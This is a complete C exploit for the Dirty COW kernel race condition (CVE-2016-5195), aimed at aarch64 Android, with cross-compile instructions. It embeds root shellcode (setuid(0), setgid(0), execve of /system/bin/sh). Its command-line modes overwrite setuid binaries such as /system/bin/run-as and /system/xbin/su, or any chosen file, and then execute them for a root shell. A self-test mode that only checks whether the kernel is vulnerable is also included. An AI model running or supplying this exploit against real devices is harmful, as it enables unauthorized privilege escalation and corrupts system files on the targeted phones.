/*
 * CVE-2016-5195 "Dirty COW" — race condition in copy-on-write handling.
 * Target: aarch64 Android, kernel 4.9.x (likely patched, but worth testing).
 *
 * Technique: race madvise(MADV_DONTNEED) against /proc/self/mem write on a
 * read-only MAP_PRIVATE mapping.  If the race wins, the backing file is
 * modified despite being opened O_RDONLY.
 *
 * Modes:
 *   --test            Non-destructive self-test on a temp file.
 *   --run-as          Overwrite /system/bin/run-as (setuid) with root payload.
 *   --su              Overwrite /system/xbin/su with root payload.
 *   --target <path>   Overwrite an arbitrary file.
 *
 * Build (cross):
 *   aarch64-linux-gnu-gcc -static -O2 -pthread -o dirtycow dirtycow.c
 */

#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <stdint.h>
#include <unistd.h>

/* ---- aarch64 shellcode: setuid(0); setgid(0); execve("/system/bin/sh") ---- */
static const unsigned char root_payload[] = {
    /* mov  x0, #0        */ 0x00, 0x00, 0x80, 0xd2,
    /* mov  x8, #105      */ 0x28, 0x0d, 0x80, 0xd2,  /* __NR_setuid */
    /* svc  #0            */ 0x01, 0x00, 0x00, 0xd4,
    /* mov  x0, #0        */ 0x00, 0x00, 0x80, 0xd2,
    /* mov  x8, #106      */ 0x48, 0x0d, 0x80, 0xd2,  /* __NR_setgid */
    /* svc  #0            */ 0x01, 0x00, 0x00, 0xd4,
    /* adr  x0, sh_path   */ 0x60, 0x00, 0x00, 0x10,  /* +12 bytes ahead */
    /* mov  x1, #0        */ 0x01, 0x00, 0x80, 0xd2,
    /* mov  x2, #0        */ 0x02, 0x00, 0x80, 0xd2,
    /* mov  x8, #221      */ 0xa8, 0x1b, 0x80, 0xd2,  /* __NR_execve */
    /* svc  #0            */ 0x01, 0x00, 0x00, 0xd4,
    /* sh_path:           */
    '/', 's', 'y', 's', 't', 'e', 'm', '/',
    'b', 'i', 'n', '/', 's', 'h', '\0',
};

/* ---- shared state between threads ---- */
static volatile int g_stop;
static void *g_map;
static size_t g_map_len;
static const void *g_payload;
static size_t g_payload_len;
static off_t g_payload_offset;

/* ---- madvise thread: repeatedly invalidate the COW page ---- */
static void *madvise_thread(void *arg) {
    (void)arg;
    while (!g_stop) {
        madvise(g_map, g_map_len, MADV_DONTNEED);
        usleep(1);
    }
    return NULL;
}

/* ---- write thread: write payload via /proc/self/mem ---- */
static void *write_thread(void *arg) {
    (void)arg;
    int fd = open("/proc/self/mem", O_RDWR);
    if (fd < 0) {
        perror("[-] open /proc/self/mem");
        return NULL;
    }
    while (!g_stop) {
        off_t target = (off_t)(uintptr_t)g_map + g_payload_offset;
        if (lseek(fd, target, SEEK_SET) < 0)
            continue;
        write(fd, g_payload, g_payload_len);
        usleep(1);
    }
    close(fd);
    return NULL;
}

/* ---- race driver ---- */
static int run_race(const char *path, const void *payload, size_t pay_len,
                    off_t pay_off, int seconds) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        fprintf(stderr, "[-] Cannot open %s: %s\n", path, strerror(errno));
        return -1;
    }

    struct stat st;
    if (fstat(fd, &st) < 0) {
        perror("[-] fstat");
        close(fd);
        return -1;
    }
    if (st.st_size == 0) {
        fprintf(stderr, "[-] %s is empty\n", path);
        close(fd);
        return -1;
    }
    if (pay_off + (off_t)pay_len > st.st_size) {
        fprintf(stderr, "[-] Payload (%zu bytes @ offset %ld) exceeds file size %ld\n",
                pay_len, (long)pay_off, (long)st.st_size);
        close(fd);
        return -1;
    }

    g_map_len = (size_t)st.st_size;
    g_map = mmap(NULL, g_map_len, PROT_READ, MAP_PRIVATE, fd, 0);
    close(fd);
    if (g_map == MAP_FAILED) {
        perror("[-] mmap");
        return -1;
    }

    /* save original bytes for comparison */
    unsigned char *original = malloc(pay_len);
    if (!original) { munmap(g_map, g_map_len); return -1; }
    memcpy(original, (char *)g_map + pay_off, pay_len);

    g_payload = payload;
    g_payload_len = pay_len;
    g_payload_offset = pay_off;
    g_stop = 0;

    printf("[*] Racing on %s (%ld bytes), payload %zu bytes @ offset %ld\n",
           path, (long)st.st_size, pay_len, (long)pay_off);
    printf("[*] Running for %d seconds...\n", seconds);

    pthread_t t_madvise, t_write;
    pthread_create(&t_madvise, NULL, madvise_thread, NULL);
    pthread_create(&t_write, NULL, write_thread, NULL);

    for (int elapsed = 0; elapsed < seconds; elapsed++) {
        sleep(1);
        /* re-read the file to check if the race won */
        int check_fd = open(path, O_RDONLY);
        if (check_fd >= 0) {
            unsigned char *buf = malloc(pay_len);
            if (buf) {
                pread(check_fd, buf, pay_len, pay_off);
                if (memcmp(buf, payload, pay_len) == 0) {
                    printf("[+] RACE WON after %d seconds!\n", elapsed + 1);
                    free(buf);
                    close(check_fd);
                    g_stop = 1;
                    pthread_join(t_madvise, NULL);
                    pthread_join(t_write, NULL);
                    munmap(g_map, g_map_len);
                    free(original);
                    return 0;
                }
                free(buf);
            }
            close(check_fd);
        }
        printf("[*] %d/%d seconds elapsed...\n", elapsed + 1, seconds);
    }

    g_stop = 1;
    pthread_join(t_madvise, NULL);
    pthread_join(t_write, NULL);

    /* final check */
    int check_fd = open(path, O_RDONLY);
    if (check_fd >= 0) {
        unsigned char *buf = malloc(pay_len);
        if (buf) {
            pread(check_fd, buf, pay_len, pay_off);
            if (memcmp(buf, payload, pay_len) == 0) {
                printf("[+] RACE WON (detected at cleanup)!\n");
                free(buf);
                close(check_fd);
                munmap(g_map, g_map_len);
                free(original);
                return 0;
            }
            free(buf);
        }
        close(check_fd);
    }

    printf("[-] Race did not win after %d seconds (kernel likely patched)\n", seconds);
    munmap(g_map, g_map_len);
    free(original);
    return 1;
}

/* ---- self-test mode ---- */
static int do_test(int seconds) {
    const char *tmp = "/data/local/tmp/dirtycow_test";
    const char *orig_text = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\n";
    const char *race_text = "BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB\n";
    size_t len = strlen(orig_text);

    printf("[*] Self-test: writing temp file %s\n", tmp);
    int fd = open(tmp, O_WRONLY | O_CREAT | O_TRUNC, 0444);
    if (fd < 0) {
        perror("[-] Cannot create temp file");
        return -1;
    }
    write(fd, orig_text, len);
    close(fd);
    chmod(tmp, 0444);

    int ret = run_race(tmp, race_text, len, 0, seconds);

    if (ret == 0) {
        printf("[+] VULNERABLE! Dirty COW race succeeded on this kernel.\n");
    } else {
        printf("[-] NOT VULNERABLE (or race did not win in time).\n");
    }

    unlink(tmp);
    return ret;
}

/* ---- setuid-overwrite mode ---- */
static int do_overwrite(const char *target, int seconds) {
    struct stat st;
    if (stat(target, &st) < 0) {
        fprintf(stderr, "[-] Target %s not found: %s\n", target, strerror(errno));
        return -1;
    }
    if (!(st.st_mode & S_ISUID)) {
        printf("[!] Warning: %s does not have setuid bit — root shell won't work even if race wins\n", target);
    }
    if ((size_t)st.st_size < sizeof(root_payload)) {
        fprintf(stderr, "[-] Target too small (%ld bytes) for payload (%zu bytes)\n",
                (long)st.st_size, sizeof(root_payload));
        return -1;
    }

    printf("[*] Attempting Dirty COW overwrite of %s\n", target);
    printf("[!] WARNING: This will corrupt %s if the race wins!\n", target);

    int ret = run_race(target, root_payload, sizeof(root_payload), 0, seconds);

    if (ret == 0) {
        printf("[+] Overwrite succeeded! Trying to exec %s for root shell...\n", target);
        fflush(stdout);
        execl(target, target, NULL);
        perror("[-] execl failed");
    }
    return ret;
}

static void usage(const char *argv0) {
    fprintf(stderr,
        "Usage: %s <mode> [--time <seconds>]\n"
        "\n"
        "Modes:\n"
        "  --test              Non-destructive race test on a temp file\n"
        "  --run-as            Overwrite /system/bin/run-as (setuid)\n"
        "  --su                Overwrite /system/xbin/su\n"
        "  --target <path>     Overwrite arbitrary file\n"
        "\n"
        "Options:\n"
        "  --time <seconds>    Race duration (default: 30)\n"
        "\n"
        "CVE-2016-5195 Dirty COW for aarch64 Android.\n"
        "Likely PATCHED on kernel 4.9.148, but worth testing.\n",
        argv0);
}

int main(int argc, char *argv[]) {
    int seconds = 30;
    int mode = 0;  /* 0=unset, 1=test, 2=run-as, 3=su, 4=target */
    const char *target_path = NULL;

    printf("=== CVE-2016-5195 Dirty COW (aarch64) ===\n");
    printf("[*] uid=%d gid=%d\n", getuid(), getgid());

    if (getuid() == 0) {
        printf("[+] Already root! No exploit needed.\n");
        return 0;
    }

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--test") == 0) {
            mode = 1;
        } else if (strcmp(argv[i], "--run-as") == 0) {
            mode = 2;
        } else if (strcmp(argv[i], "--su") == 0) {
            mode = 3;
        } else if (strcmp(argv[i], "--target") == 0 && i + 1 < argc) {
            mode = 4;
            target_path = argv[++i];
        } else if (strcmp(argv[i], "--time") == 0 && i + 1 < argc) {
            seconds = atoi(argv[++i]);
            if (seconds < 1) seconds = 1;
            if (seconds > 300) seconds = 300;
        } else {
            usage(argv[0]);
            return 1;
        }
    }

    if (mode == 0) {
        usage(argv[0]);
        return 1;
    }

    switch (mode) {
    case 1:
        return do_test(seconds);
    case 2:
        return do_overwrite("/system/bin/run-as", seconds);
    case 3:
        return do_overwrite("/system/xbin/su", seconds);
    case 4:
        return do_overwrite(target_path, seconds);
    }

    return 1;
}
